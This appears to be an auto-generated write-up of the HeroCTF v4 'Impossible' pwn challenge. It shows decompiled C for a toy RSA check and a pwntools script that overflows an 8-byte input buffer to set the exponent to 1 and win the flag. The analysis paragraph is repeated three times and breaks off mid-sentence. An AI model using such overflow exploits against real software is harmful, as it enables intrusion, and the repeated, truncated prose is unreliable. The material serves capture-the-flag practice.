# Impossible

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7D5EB2D154F01D5B`
> Repository: HeroCTF/HeroCTF_v4
> Original path: Pwn/Impossible/README.md
> Source: https://github.com/HeroCTF/HeroCTF_v4/blob/33057ed37e9c119c4ac9f949c9c14c451e46af4c/Pwn/Impossible/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** HeroCTF V 4
**Difficulty:** 

## Description

Your colleague trolls you by giving you an impossible challenge, betting $100 that you won't succeed. Show him who's the boss! Host : pwn.heroctf.fr Port : 8001 Format : <REDACTED_FLAG> Author : SoEasY

## Concept

Your colleague trolls you by giving you an impossible challenge, betting $100 that you won't succeed. Show him who's the boss! Host : pwn.heroctf.fr Port : 8001 Format : <REDACTED_FLAG> Author : SoEasY

## Objective

Reproduce the documented solution for Impossible and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write up
- Write up (command 2)
- Write up (command 3)

## Tools

python, pwntools, file

## Phases

### analysis: Write up

After opening the challenge in IDA, we can take a look at the main: So this is basically an RSA encryption algorithm with random values as p, q and e which is annoying. We can see that an integer m is read on stdin on 16 bytes as a string and will later be converted to an int with the atoi() function. Let's see m in memory: We can here see that the m value is a char[8]: if we enter more than 8 bytes in m, we will overflow on the e value which is very interesting because e is the exponent in the

```c
int __cdecl main(int argc, const char **argv, const char **envp){
  unsigned int v3; // eax
  unsigned int v4; // r12d
  unsigned int v5; // ebx
  unsigned int v6; // eax
  char v8; // [rsp+1Bh] [rbp-25h]
  FILE *stream; // [rsp+28h] [rbp-18h]

  puts(
    "If you can find a value such that encrypt(value) == 12345, I'll give you my flag.\n"
    "But don't try to much, it's impossible: I'm using a home made RSA algorithm with random values!");
  fflush(_bss_start);
  v3 = time(0LL);
  srand(v3);
  p = rand() % 36341 + 10000;
  srand(p);
  q = rand() % 36341 + 10000;
  srand(q);
  e = rand() % 36341 + 10000;
  n = p * q;
  phi = (p - 1) * (q - 1);
  printf("Enter a value to encrypt: ");
  fflush(_bss_start);
  fgets(m, 16, stdin);
  v4 = n;
  v5 = e;
  v6 = atoi(m);
  
  if ( (unsigned int)modular_exponentiation(v6, v5, v4) == 12345){
    stream = fopen("flag.txt", "r");
    while ( 1 ){
      v8 = fgetc(stream);
      if ( v8 == -1 )
        break;
      putchar(v8);
    }
  }else{
    puts("I told you, no one can solve this. You'll never get my flag!");
  }
  fflush(_bss_start);
  return 0;
}
```

### analysis: Write up (command 2)

After opening the challenge in IDA, we can take a look at the main: So this is basically an RSA encryption algorithm with random values as p, q and e which is annoying. We can see that an integer m is read on stdin on 16 bytes as a string and will later be converted to an int with the atoi() function. Let's see m in memory: We can here see that the m value is a char[8]: if we enter more than 8 bytes in m, we will overflow on the e value which is very interesting because e is the exponent in the

Documented artifact:
.bss:0x4040 m         db 8 dup(?)
.bss:0x4048 e         dd ?

### analysis: Write up (command 3)

After opening the challenge in IDA, we can take a look at the main: So this is basically an RSA encryption algorithm with random values as p, q and e which is annoying. We can see that an integer m is read on stdin on 16 bytes as a string and will later be converted to an int with the atoi() function. Let's see m in memory: We can here see that the m value is a char[8]: if we enter more than 8 bytes in m, we will overflow on the e value which is very interesting because e is the exponent in the

```py
from pwn import *

r = process("./Impossible")

buf = b'12345'
# This way, atoi(12345\x00\x00\x00) = 12345
buf += b'\x00' * 3
# e = 1
buf += p64(1)

log.success(f"Payload length: {len(buf)}")
r.sendline(buf)
flag = r.recvall().split(b' ')[-1].decode()
info(f"FLAG: {flag}")
```

## Source

- Repository: `HeroCTF/HeroCTF_v4`
- Path: `Pwn/Impossible/README.md`
- Commit: `33057ed37e9c119c4ac9f949c9c14c451e46af4c`
- URL: https://github.com/HeroCTF/HeroCTF_v4/blob/33057ed37e9c119c4ac9f949c9c14c451e46af4c/Pwn/Impossible/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
